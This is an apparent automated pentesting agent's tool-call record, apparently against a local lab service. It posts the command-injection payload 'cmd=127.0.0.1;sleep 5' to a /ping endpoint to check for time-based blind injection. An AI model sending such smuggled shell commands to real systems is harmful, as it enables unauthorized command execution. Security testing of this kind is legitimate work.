# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试cmd参数并注入sleep验证盲注

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 若响应延迟\u003e3s则确认时间盲注","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"cmd=127.0.0.1;sleep 5","show-request":"yes","timeout":20,"url":"http://127.0.0.1:32800/ping"},"human_readable_thought":"测试cmd参数并注入sleep验证盲注","identifier":"test_ping_cmd_param","next_movements":[{"id":"recon_target","op":"doing"}]}
```

